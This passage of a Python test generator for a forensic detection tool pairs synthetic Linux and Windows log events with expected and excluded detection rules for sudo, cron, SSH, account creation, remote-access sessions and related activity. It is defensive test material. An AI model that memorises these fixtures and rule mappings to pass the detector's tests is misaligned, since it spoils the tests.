     "al: Error executing command as another user: Not authorized [USER=root] [TTY=unknown] [CWD=/home/al] [COMMAND=/usr/bin/id]", user="al",
     target_user="root", cwd="/home/al", command="/usr/bin/id", reason="Error executing command as another user: Not authorized"),
     ["execution.linux_sudo_command"])
case("cron command", syslog("cron_command", "CRON", "(root) CMD (/usr/local/bin/job)", "var/log/syslog", user="root", command="/usr/local/bin/job"),
     ["execution.linux_cron_command"])
case("cron reload", syslog("message", "cron", "(*system*) RELOAD (/etc/crontab)", "var/log/syslog"), [],
     ["execution.linux_cron_command", "persistence.linux_crontab_change"], "cron saying it reads its files again, with no command")
case("shell history command", linux("shell_history", "command", "home/al/.bash_history", shell="bash", user="al", number=3, command="id"),
     ["execution.shell_history"])
case("the word history in syslog", syslog("message", "bash", "HISTORY: PID=3 UID=0 id", "var/log/syslog"), [], ["execution.shell_history"],
     "a line in another log, not the history file")
for kind, file in (("login", "wtmp"), ("logout", "wtmp"), ("failed_login", "btmp"), ("last_login", "lastlog")):
    case(f"Linux {file} {kind}", linux("linux_login_records", kind, f"var/log/{file}", file=file, user="al", terminal="pts/0", host="198.51.100.7"),
         ["logon.linux_login_record"])
case("Linux wtmp boot", linux("linux_login_records", "boot", "var/log/wtmp", file="wtmp", user="reboot", terminal="~"), [],
     ["logon.linux_login_record"], "the system starting, under the name reboot; nobody logged in")
case("wtmpdb login", linux("linux_login_database", "login", "var/lib/wtmpdb/wtmp.db", file="wtmp.db", user="al", terminal="pts/0", service="sshd"),
     ["logon.linux_login_database"])
case("wtmpdb boot", linux("linux_login_database", "boot", "var/lib/wtmpdb/wtmp.db", file="wtmp.db", user="reboot"), [],
     ["logon.linux_login_database"], "the system starting")
case("SSH login accepted", syslog("ssh_login_accepted", "sshd", "Accepted publickey for al from 198.51.100.7 port 4022 ssh2: ED25519 SHA256:x",
     user="al", source_ip="198.51.100.7", source_port=4022, method="publickey"), ["logon.linux_auth_log", "lateral_movement.linux_ssh_login"])
case("SSH login failed", syslog("ssh_login_failed", "sshd", "Failed password for root from 198.51.100.7 port 4022 ssh2", user="root",
     source_ip="198.51.100.7", source_port=4022, method="password"), ["logon.linux_auth_log"], ["lateral_movement.linux_ssh_login"],
     "a refused login is not a way in")
case("SSH connection closed", syslog("ssh_connection_closed", "sshd", "Connection closed by 198.51.100.7 port 4022", source_ip="198.51.100.7",
     source_port=4022), [], ["logon.linux_auth_log", "lateral_movement.linux_ssh_login"], "a connection that ended, not a login or logout")
case("Linux login in the audit log", linux("linux_audit", "login", AUDIT_LOG, serial=11, types=["USER_LOGIN"], account="al", result="failed",
     address="198.51.100.7"), ["logon.linux_audit"])
case("Linux account added", syslog("user_added", "useradd", "new user: name=eve, UID=1005, GID=1005, home=/home/eve, shell=/bin/bash, from=none",
     user="eve", uid=1005), ["persistence.linux_account_change"])
case("Linux useradd without a new account", syslog("message", "useradd", "failed adding user 'eve', exit code: 9"), [],
     ["persistence.linux_account_change"], "no account was made")
case("Linux account change in the audit log", linux("linux_audit", "account_change", AUDIT_LOG, serial=12, types=["ADD_USER"], account="eve",
     operation="add-user", result="success"), ["persistence.linux_account_change_audit"])
case("Linux service start in the audit log", linux("linux_audit", "service_started", AUDIT_LOG, serial=13, types=["SERVICE_START"], unit="cron",
     result="success"), [], ["persistence.linux_account_change_audit"], "a unit starting, not an account")
case("crontab replaced", syslog("crontab_replaced", "crontab", "(al) REPLACE (al)", "var/log/syslog", user="al", crontab_of="al"),
     ["persistence.linux_crontab_change"])
case("crontab listed", syslog("crontab_listed", "crontab", "(al) LIST (al)", "var/log/syslog", user="al", crontab_of="al"), [],
     ["persistence.linux_crontab_change"], "read, not changed")
case("Linux firewall packet", syslog("firewall_packet", "kernel", "[UFW BLOCK] IN=eth0 OUT= SRC=198.51.100.7 DST=192.0.2.1 PROTO=TCP SPT=4 DPT=22",
     "var/log/kern.log", rule="[UFW BLOCK]", source_ip="198.51.100.7", dest_ip="192.0.2.1", dest_port=22), ["network.linux_firewall_packet"])
case("Linux kernel network message", syslog("promiscuous_mode", "kernel", "device eth0 entered promiscuous mode", "var/log/kern.log",
     interface="eth0"), [], ["network.linux_firewall_packet"], "an interface listening to all traffic; no packet is named")


def journal(action, program, message, comm=None, exe=None, uid="0", transport="syslog", **parsed):
    """A systemd journal entry (docs/journal.md)."""
    f = {"_TRANSPORT": transport, "_HOSTNAME": "web1", "SYSLOG_IDENTIFIER": program, "MESSAGE": message}
    if transport != "kernel":
        f.update(_COMM=comm or program, _EXE=exe or f"/usr/sbin/{program}", _UID=uid)
    b = {"seqnum": 7, "linked": True}
    if action != "message":
        b["parsed"] = {"action": action, **parsed}
    return linux("systemd_journal", "entry", "var/log/journal/0123456789abcdef0123456789abcdef/system.journal", **b, fields=f)


case("journal: sudo command", journal("sudo_command", "sudo", "al : TTY=pts/0 ; PWD=/home/al ; USER=root ; COMMAND=/usr/bin/id", user="al",
     terminal="pts/0", cwd="/home/al", target_user="root", command="/usr/bin/id"), ["execution.linux_journal_sudo_command"])
case("journal: sudo command continued", journal("sudo_command_continued", "sudo", "al : (command continued) more", user="al", command="more"), [],
     ["execution.linux_journal_sudo_command"], "the rest of a long command, in an entry of its own")
case("journal: pkexec command", journal("pkexec_command", "pkexec", "al: Executing command [USER=root] [TTY=unknown] [CWD=/home/al] [COMMAND=/usr/bin/id]",
     exe="/usr/bin/pkexec", uid="1000", user="al", target_user="root", cwd="/home/al", command="/usr/bin/id"), ["execution.linux_journal_sudo_command"])
case("journal: cron command", journal("cron_command", "CRON", "(root) CMD (/usr/local/bin/job)", comm="cron", exe="/usr/sbin/cron", user="root",
     command="/usr/local/bin/job"), ["execution.linux_journal_cron_command"])
case("journal: cron reload", journal("message", "cron", "(*system*) RELOAD (/etc/crontab)"), [],
     ["execution.linux_journal_cron_command", "persistence.linux_journal_crontab_change"], "cron saying it reads its files again, with no command")
case("journal: SSH login accepted", journal("ssh_login_accepted", "sshd", "Accepted publickey for al from 198.51.100.7 port 4022 ssh2: ED25519 SHA256:x",
     user="al", source_ip="198.51.100.7", source_port=4022, method="publickey"),
     ["logon.linux_journal_auth", "lateral_movement.linux_journal_ssh_login"])
case("journal: SSH login failed", journal("ssh_login_failed", "sshd", "Failed password for root from 198.51.100.7 port 4022 ssh2", user="root",
     source_ip="198.51.100.7", source_port=4022, method="password"), ["logon.linux_journal_auth"], ["lateral_movement.linux_journal_ssh_login"],
     "a refused login is not a way in")
case("journal: SSH connection closed", journal("ssh_connection_closed", "sshd", "Connection closed by 198.51.100.7 port 4022",
     source_ip="198.51.100.7", source_port=4022), [], ["logon.linux_journal_auth", "lateral_movement.linux_journal_ssh_login"],
     "a connection that ended, not a login or logout")
case("journal: account added", journal("user_added", "useradd", "new user: name=eve, UID=1005, GID=1005, home=/home/eve, shell=/bin/bash, from=none",
     user="eve", gid=1005), ["persistence.linux_journal_account_change"])
case("journal: useradd without a new account", journal("message", "useradd", "failed adding user 'eve', exit code: 9"), [],
     ["persistence.linux_journal_account_change"], "no account was made")
case("journal: crontab replaced", journal("crontab_replaced", "crontab", "(al) REPLACE (al)", user="al", crontab_of="al"),
     ["persistence.linux_journal_crontab_change"])
case("journal: crontab listed", journal("crontab_listed", "crontab", "(al) LIST (al)", user="al", crontab_of="al"), [],
     ["persistence.linux_journal_crontab_change"], "read, not changed")
case("journal: firewall packet", journal("firewall_packet", "kernel", "[UFW BLOCK] IN=eth0 OUT= SRC=198.51.100.7 DST=192.0.2.1 PROTO=TCP SPT=4 DPT=22",
     transport="kernel", rule="[UFW BLOCK]", source_ip="198.51.100.7", dest_ip="192.0.2.1", dest_port=22), ["network.linux_journal_firewall_packet"])
case("journal: kernel network message", journal("promiscuous_mode", "kernel", "device eth0 entered promiscuous mode", transport="kernel",
     interface="eth0"), [], ["network.linux_journal_firewall_packet"], "an interface listening to all traffic; no packet is named")

def applog(artifact, kind, rel, **body):
    """An event of a Windows application log (docs/app-logs.md)."""
    e = linux(artifact, kind, rel, **body)
    e["source"]["source_id"] = "forensicat-src-app"
    return e


MPLOG = "ProgramData/Microsoft/Windows Defender/Support/MPLog-20240701-080000.log"
case("Defender scan time of a process", applog("defender_log", "scan_time", MPLOG, process="rclone.exe", pid=5244, total_time_ms=120, count=9),
     ["execution.defender_scan_record"])
case("Defender command line reported", applog("defender_log", "command_line_lowfi", MPLOG, command_line="reg.exe add HKLM\\X"),
     ["execution.defender_scan_record"])
case("Defender detection in a file", applog("defender_log", "detection", MPLOG, threat="HackTool:Win32/MadeUp",
     resources=[{"type": "file", "path": "C:\\t.exe"}]), [], ["execution.defender_scan_record"], "a file that was found; it need not have run")
SC = "ScreenConnect/App_Data/"
case("ScreenConnect command run", applog("screenconnect_database", "command_run", SC + "Session.db", session_name="WS", Data="whoami"),
     ["execution.screenconnect_command"], ["lateral_movement.screenconnect_session"])
case("ScreenConnect connection", applog("screenconnect_database", "connected", SC + "Session.db", session_name="WS", NetworkAddress="198.51.100.7"),
     ["lateral_movement.screenconnect_session"], ["execution.screenconnect_command"])
case("ScreenConnect session renamed", applog("screenconnect_database", "session_event", SC + "Session.db", session_name="WS",
     event_type_name="ModifiedName"), [], ["lateral_movement.screenconnect_session", "execution.screenconnect_command"], "nobody connected and nothing ran")
case("ScreenConnect account login", applog("screenconnect_config", "account_last_login", SC + "User.xml", user="admin"), ["logon.screenconnect_account"])
case("ScreenConnect account created", applog("screenconnect_config", "account_created", SC + "User.xml", user="admin"), [],
     ["logon.screenconnect_account"], "nobody logged in")
AD = "ProgramData/AnyDesk/"
case("AnyDesk session accepted by a user", applog("anydesk_log", "incoming_session", AD + "connection_trace.txt", accepted_by="User", remote_id="111222333"),
     ["lateral_movement.anydesk_session"])
case("AnyDesk address of the other side", applog("anydesk_log", "remote_address", AD + "ad_svc.trace", remote_address="198.51.100.7", remote_port=41314),
     ["lateral_movement.anydesk_session"])
case("AnyDesk own address", applog("anydesk_log", "own_address", AD + "ad_svc.trace", own_address="192.0.2.10"), [],
     ["lateral_movement.anydesk_session"], "this computer's own address, not the other side's")
case("AnyDesk file transfer", applog("anydesk_log", "transfer_finished", AD + "file_transfer_trace.txt", direction="download", file="tool.zip"),
     ["network.anydesk_file_transfer"], ["lateral_movement.anydesk_session"])
case("AnyDesk started", applog("anydesk_log", "program_started", AD + "ad_svc.trace", command_line="--service"), [],
     ["network.anydesk_file_transfer", "lateral_movement.anydesk_session"], "the program starting, without a session or a transfer")
TV = "Program Files/TeamViewer/"
case("TeamViewer incoming connection", applog("teamviewer_log", "session_started", TV + "Connections_incoming.txt", direction="incoming",
     partner_id="666555444"), ["lateral_movement.teamviewer_session"])
case("TeamViewer log started", applog("teamviewer_log", "log_started", TV + "TeamViewer15_Logfile.log", message="Logger started."), [],
     ["lateral_movement.teamviewer_session"], "the program starting, without a session")
case("PowerShell history command", applog("powershell_history", "command", "Users/ana/AppData/Roaming/Microsoft/Windows/PowerShell/PSReadLine/ConsoleHost_history.txt",
     user="ana", number=3, command="whoami /all"), ["powershell.command_history"], ["execution.shell_history"])
case("bash history command that starts PowerShell", linux("shell_history", "command", "home/ana/.bash_history", user="ana", shell="bash", number=1,
     command="pwsh"), ["execution.shell_history"], ["powershell.command_history"], "typed in bash, not in PowerShell")

CAM = "Software\\Microsoft\\Windows\\CurrentVersion\\CapabilityAccessManager\\ConsentStore\\webcam\\NonPackaged\\C:#Tools#x.exe"
CAM_USE = {"capability": "webcam", "app_type": "desktop program", "path": "C:\\Tools\\x.exe"}
case("camera use started (registry)", value_event("app_permission_use", CAM, CAM_USE, "LastUsedTimeStart", "Users/bob/NTUSER.DAT"),
     ["execution.app_permission_registry"], ["execution.app_permission_database"])
case("camera use stopped (registry)", value_event("app_permission_use", CAM, CAM_USE, "LastUsedTimeStop", "Users/bob/NTUSER.DAT"), [],
     ["execution.app_permission_registry"], "the same use as the start's row")
CAMDB = "ProgramData/Microsoft/Windows/CapabilityAccessManager/CapabilityAccessManager.db"
case("microphone use started (database)", applog("windows_app_permissions", "permission_use_started", CAMDB, capability="microphone",
     path="C:\\Tools\\x.exe"), ["execution.app_permission_database"])
case("permission asked for (database)", applog("windows_app_permissions", "permission_prompt_shown", CAMDB, capability="microphone"), [],
     ["execution.app_permission_database"], "the person was asked; nothing says the program got it")
TRANSCRIPT = "ProgramData/Microsoft/Diagnosis/EventTranscript/EventTranscript.db"
case("summary of a program's use", applog("windows_event_transcript", "diagnostic_event", TRANSCRIPT,
     event_name="Win32kTraceLogging.AppInteractivitySummary", application={"file_name": "x.exe", "sha1": None, "program_id": "0"}),
     ["execution.app_interactivity"])
case("inventory of an installed program", applog("windows_event_transcript", "diagnostic_event", TRANSCRIPT,
     event_name="Microsoft.Windows.Inventory.Core.InventoryApplicationAdd"), [], ["execution.app_interactivity"], "installed, not run")
WER = "ProgramData/Microsoft/Windows/WER/ReportArchive/AppCrash_x.exe_1/Report.wer"
case("crash report", applog("windows_error_report", "error_report", WER, event_type="APPCRASH", app_path="C:\\Tools\\x.exe"),
     ["execution.error_report"])
case("crash report sent", applog("windows_error_report", "error_report_sent", WER, event_type="APPCRASH", app_path="C:\\Tools\\x.exe"), [],
     ["execution.error_report"], "when the report went out, not when the program ran")
case("report without a program's path", applog("windows_error_report", "error_report", WER, event_type="WindowsUpdateFailure3",
     app_name="Windows Update"), [], ["execution.error_report"], "it names no program file")
UAL = "Windows/System32/LogFiles/Sum/Current.mdb"
case("server role used by a user", applog("user_access_logging", "client", UAL, event="client_last_access", user="CONTOSO\\ana",
     address="192.0.2.7", role="File Server"), ["logon.user_access"])
case("server role last seen", applog("user_access_logging", "role", UAL, event="role_last_seen", role="File Server"), [],
     ["logon.user_access"], "it names no user or address")

if __name__ == "__main__":
    # bytes, so the output is UTF-8 with \n line ends on every platform
    import sys

    sys.stdout.buffer.write(
        "".join(json.dumps(c, ensure_ascii=False, sort_keys=False) + "\n" for c in CASES).encode("utf-8")
    )
